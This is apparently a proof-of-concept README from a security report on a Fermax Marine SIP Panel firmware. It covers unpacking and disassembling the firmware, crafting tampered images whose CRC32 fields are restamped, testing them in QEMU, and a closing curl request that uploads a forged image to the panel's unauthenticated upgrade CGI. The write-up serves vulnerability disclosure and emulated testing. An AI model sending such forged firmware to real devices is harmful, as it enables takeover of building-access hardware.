# B15-01 PoC — Fermax Marine SIP Panel 3919, firmware 2.12.44.5.8

Unauthenticated recovery-mode upgrade CGI (`/cgi-bin/ota-upgrade-cgi`, TCP 8080) + firmware integrity = CRC32 only
(`/lib/libota.so`). Everything below was run on the analysis server against unpacked files and QEMU; no real device
was contacted. Paths are relative to the report directory unless noted; scratch work belongs in `_work/`.

## 1. Unpack (read-only on the firmware)

```sh
7z x FermaxSIPPanel2124458.zip -o zip          # -> Fermax_SIP_Panel-3919-full-V0.2.2-2.12.44.5.8-1861-D0.29.0-T2024-01-22-10.22.09.z
Z=zip/Fermax_SIP_Panel-2.12.44.5.8/*.z
mkdir -p x && unsquashfs -o 2255056  -d x/rootfs "$Z"   # fs1 -> /
unsquashfs -o 9504976  -d x/part2  "$Z"                # fs2 -> /customer
unsquashfs -o 14043344 -d x/part3  "$Z"                # fs3 -> /config
```

## 2. Static evidence

```sh
D="llvm-objdump -d --triple=thumbv7-linux-gnueabihf --no-show-raw-insn"
$D --start-address=0x10f20 --stop-address=0x10f9a x/rootfs/webroot/cgi-bin/ota-upgrade-cgi   # getenv CONTENT_LENGTH/REQUEST_METHOD/QUERY_STRING/REMOTE_ADDR
$D --start-address=0x11a5c --stop-address=0x11b5c x/rootfs/webroot/cgi-bin/ota-upgrade-cgi   # version gate -> ota_isValidTypeHdr -> ... -> ota_ProgramBin -> ota_switchSides -> reboot
$D --start-address=0x4300 --stop-address=0x4430 x/rootfs/lib/libota.so                      # ota_isValidTypeHdr: magic + CRC32
$D --start-address=0x4d9c --stop-address=0x5184 x/rootfs/lib/libota.so                      # ota_ProgramBin: header CRC32, payload CRC32 after pwrite
python3 -I craft.py info "$Z"                                                              # every stored CRC32 vs. the bytes
```

## 3. Craft the images

```sh
python3 -I craft.py make "$Z" img/
# img/t2_orig.z                   vendor image, untouched
# img/t3_tampered_stale_crc.z     28 bytes changed (BinHdr date string, rootfs SquashFS mkfs_time), CRC32 fields as shipped
# img/t4_tampered_restamped.z     same bytes, all CRC32 fields recomputed
```

## 4. Level 2 — the firmware's own `libota.so` under qemu-arm

```sh
sh build_ota_check.sh x/rootfs ota_check          # clang --target=armv7-linux-gnueabihf -fuse-ld=lld ... -lota (freestanding harness)
sh run_l2.sh x/rootfs "$PWD/ota_check" img out/   # qemu-arm -L x/rootfs ./ota_check img/<image>.z  (exit 0 = accepted, 1 = rejected)
```
Recorded output: `evidence/l2_qemu_user/transcript.txt`.

## 5. Level 1 — full-system QEMU (vendor rootfs, maintenance-key branch)

```sh
python3 -I emu/build_ramfs.py x emu run/maintenance.cpio    # merges x/rootfs, x/part2 (-> /customer), x/part3 (-> /config) + emu/{init,sigmastar_init,demo}.sh
python3 -I emu/vm_poc.py --cpio run/maintenance.cpio --out run/run1 --plan emu/plan.json --tag run1
```
`emu/plan.json` lists the requests; edit its `file` entries to point at your `img/` directory. `vm_poc.py` boots one
VM (QEMU 10.2.1, `-M virt,highmem=off -cpu cortex-a15 -m 512`, Debian `vmlinuz-6.1.0-50-armmp`, RAM-only initramfs,
hostfwd on `127.0.0.1` only), waits for `rc init done` and for the httpd port, runs the `curl` requests without any
credential, saves every response plus the guest serial console, and powers the guest off (`pgrep -a qemu-system`
afterwards must not list `B15-01`). Recorded output: `evidence/l1_fullsystem_run1/`.

Lab prerequisites / deviations from a real panel:
- generic 6.1 kernel instead of the vendor 4.9.84; no SPI-NAND, so `/proc/nand_flash_id` and `/dev/mtd*` are missing
  and the upgrade chain stops at `get_partition_table` (before `ota_ProgramBin`): no flash write, side switch or
  reboot is emulated;
- two start-up scripts are replaced: `emu/sigmastar_init.sh` (no ubi/mtdblock mounts, tmpfs `/userdata`) and
  `emu/demo.sh` (virtio NIC configured by hand instead of `brctl`; `postdetect` forced to 1 to stand in for the boot
  key that `/sbin/getFirstEvent` reports);
- no vendor binary is modified; `build_ramfs.py` copies every other file byte-for-byte.

## 6. Exploit request (what the recovery UI sends, minus the UI)

```sh
curl -F 'filename=@img/t4_tampered_restamped.z;type=application/octet-stream' \
     'http://<panel>:8080/cgi-bin/ota-upgrade-cgi?page=upgrade_and_reboot&action=submit'
```

## Evidence index

| Path | Content |
|---|---|
| `evidence/l1_fullsystem_run1/` | `argv.txt` (QEMU), `summary.json`, `guest_before.txt` (netstat, no httpd.conf), `t*.{hdr,http,console.txt,curl.txt}`, `transcript.txt` |
| `evidence/l2_qemu_user/` | `transcript.txt`, `t2_orig.out`, `t3_tampered_stale_crc.out`, `t4_tampered_restamped.out` |
| `evidence/craft_info.txt`, `craft_make.txt` | `craft.py info/make` output (CRC32 values, hashes of the PoC images) |
| `evidence/binary_hashes.txt` | sha256 of the quoted firmware files |
| `../emulation_evidence/` | earlier independent boot record (`README_run.md`) |
